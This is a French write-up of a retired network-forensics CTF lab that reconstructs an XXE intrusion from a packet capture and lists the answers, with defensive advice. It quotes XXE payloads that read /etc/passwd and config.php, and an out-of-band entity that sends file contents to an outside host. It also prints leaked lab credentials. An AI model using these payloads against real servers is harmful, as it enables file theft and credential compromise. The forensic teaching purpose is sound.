# Day 014 — XXE Infiltration Lab

| | |
|---|---|
| Plateforme | [CyberDefenders](https://cyberdefenders.org/blueteam-ctf-challenges/xxe-infiltration/) |
| Catégorie | Network Forensics |
| Difficulté | Easy — Retired |
| Date | 2026-08-31 |
| Outils | Wireshark, Brim |

Lab retiré, donc les réponses sont incluses.

## Contexte

Une alerte a détecté du XML anormal traité par le serveur → suspicion d'attaque **XXE (XML External Entity)**. À partir d'un PCAP (`XXEInfiltration.pcap`), il faut reconstituer comment l'attaquant est entré et ce qu'il a fait.

Rappel XXE : le XML permet de définir des « entités ». Une **entité externe** peut pointer vers un fichier du serveur (`<!ENTITY xxe SYSTEM "file:///etc/passwd">`). Si le serveur parse ce XML sans protection, il lit le fichier et le renvoie dans la réponse → lecture de fichiers arbitraires à distance.

Acteurs : attaquant `210.106.114.183`, victime `50.239.151.185` (`pageturner4books.net`).

## Q1 — Port ouvert le plus élevé (scan de ports)

Dans un SYN scan, la victime renvoie un `SYN-ACK` **uniquement sur les ports ouverts**, et le **port source** de ce `SYN-ACK` est le port ouvert. Filtre :

```
tcp.flags.syn==1 && tcp.flags.ack==1
```

Les `SYN-ACK` de la victime partent de deux ports seulement : **80** (HTTP) et **3306** (MySQL). Le plus élevé :

![Q1 - SYN scan, ports ouverts](screenshots/01-q1-syn-scan-ports.png)

**Réponse : `3306`** — ATT&CK T1046 (Network Service Discovery).

## Q2 — Script PHP vulnérable au XXE

Le XXE arrive par un POST contenant du XML. Filtre :

```
http.request.method == POST
```

Plusieurs POST vers `/review/upload.php` ont un Protocol `HTTP/XML` → ils transportent du XML. C'est le script qui parse le XML, donc le point vulnérable.

![Q2 - POST vers /review/upload.php](screenshots/02-q2-post-upload-php.png)

**Réponse : `/review/upload.php`** — ATT&CK T1190 (Exploit Public-Facing Application).

## Q3 — Premier fichier XML malveillant

En suivant le flux HTTP du premier upload (`Follow HTTP Stream`), on voit le fichier `TheGreatGatsby.xml` (nom déguisé en critique de livre) avec la charge XXE de test :

```xml
<!ENTITY xxe SYSTEM "file:///etc/passwd" >
<foo>&xxe;</foo>
```

Lire `/etc/passwd` est le probe classique pour **confirmer que le XXE fonctionne** — c'est donc bien le point d'entrée initial.

![Q3 - TheGreatGatsby.xml (/etc/passwd)](screenshots/03-q3-thegreatgatsby-passwd.png)

**Réponse : `TheGreatGatsby.xml`**

## Q4 — Fichier de configuration lu

Un upload suivant (`ToKillaMockingbird.xml`) pointe cette fois l'entité vers le fichier de config de l'appli :

```xml
<!ENTITY xxe SYSTEM "file:///var/www/html/config.php" >
```

![Q4 - XXE vers config.php](screenshots/04-q4-config-php-xxe.png)

**Réponse : `config.php`** — ATT&CK T1083 (File and Directory Discovery).

## Q5 — Mot de passe de la base de données

La réponse HTTP à cet upload renvoie le contenu de `config.php` (le XXE l'exfiltre), avec les identifiants MySQL en clair :

```php
$db_host = 'localhost';
$db_name = 'pageturner';
$db_user = 'webuser';
$db_pass = 'Winter2024';
```

![Q5 - contenu de config.php (mot de passe)](screenshots/05-q5-config-php-motdepasse.png)

**Réponse : `Winter2024`** — ATT&CK T1552.001 (Credentials In Files).

## Q6 — Première connexion MySQL

L'attaquant utilise les creds volés pour se connecter à MySQL (port 3306, ouvert d'après Q1). Filtre :

```
mysql.login_request
```

Attention au piège : des `login_request` existent dès ~11:47 UTC (phase de scan), **avant** le vol de la config (dont la réponse est datée `12:03:12 GMT`). La première connexion **après** le vol est le paquet 88348, à `UTC Arrival Time: May 31, 2024 12:08:49 UTC`.

![Q6 - mysql.login_request](screenshots/06-q6-mysql-login-request.png)

**Réponse : `2024-05-31 12:08`** — ATT&CK T1078 (Valid Accounts).

## Q7 — Web-shell

Un dernier upload (`PrideandPrejudice.xml`) utilise un XXE out-of-band qui référence `booking.php`, identifié comme le web-shell de l'attaquant :

```xml
<!ENTITY % payload SYSTEM "http://203.0.113.15/booking.php">
<!ENTITY % internals "<!ENTITY file SYSTEM 'php://filter/read=convert.base64-encode/resource=%payload;'>">
```

![Q7 - booking.php](screenshots/07-q7-booking-php.png)

**Réponse : `booking.php`** — ATT&CK T1505.003 (Web Shell).

> Note honnête : j'ai d'abord pensé que `booking.php` (hébergé sur le serveur OOB `203.0.113.15`) n'était pas le web-shell mais un simple relais d'exfiltration XXE, et j'ai cherché un autre `.php`. Le lab attend bien `booking.php` — leçon : ne pas surinterpréter, la réponse acceptée fait foi.

## Récapitulatif

| Q | Élément | Réponse |
|---|---|---|
| 1 | Port ouvert le plus élevé | `3306` |
| 2 | Script PHP vulnérable | `/review/upload.php` |
| 3 | 1er XML malveillant | `TheGreatGatsby.xml` |
| 4 | Fichier de config lu | `config.php` |
| 5 | Mot de passe DB | `Winter2024` |
| 6 | 1re connexion MySQL (UTC) | `2024-05-31 12:08` |
| 7 | Web-shell | `booking.php` |

Chaîne d'attaque :

```
scan de ports -> 80 (web) et 3306 (MySQL) ouverts
   -> XXE sur /review/upload.php : TheGreatGatsby.xml teste /etc/passwd
   -> ToKillaMockingbird.xml lit config.php -> vol des creds webuser / Winter2024
   -> connexion à MySQL (3306) avec les creds volés (12:08:49 UTC)
   -> web-shell booking.php (RCE / persistance)
```

Mapping MITRE ATT&CK : T1046 (Network Service Discovery), T1190 (Exploit Public-Facing App), T1083 (File Discovery), T1552.001 (Credentials In Files), T1078 (Valid Accounts), T1505.003 (Web Shell).

## Ce que je retiens

Retour au PCAP après plusieurs labs SOC/cloud, et un bel enchaînement de filtres Wireshark. Deux points clés. D'abord la lecture d'un SYN scan : `SYN-ACK` de la victime = port ouvert, le port source donne le numéro. Ensuite, la puissance du XXE : ce n'est pas qu'une lecture de fichier « pour le principe » — lire `config.php` a livré les identifiants MySQL en clair, transformant une faille web en compromission complète de la base. Le piège du Q6 (des login MySQL avant le vol des creds) rappelle qu'il faut corréler les événements dans le temps, pas prendre bêtement la première ligne d'un filtre.

## Côté défense

- Désactiver le traitement des entités externes dans le parseur XML (la correction de fond du XXE).
- Ne jamais stocker de mot de passe en clair dans un fichier de config ; utiliser des secrets et des mots de passe forts (`Winter2024` est faible).
- Restreindre l'exposition de MySQL (3306) : pas d'accès depuis Internet, filtrage par IP.
- Interdire l'upload/exécution de `.php` dans les dossiers d'upload ; surveiller la création de fichiers `.php` inattendus (web-shell).
- Alerter sur le trafic sortant du serveur vers des IP externes inconnues (exfiltration XXE out-of-band).
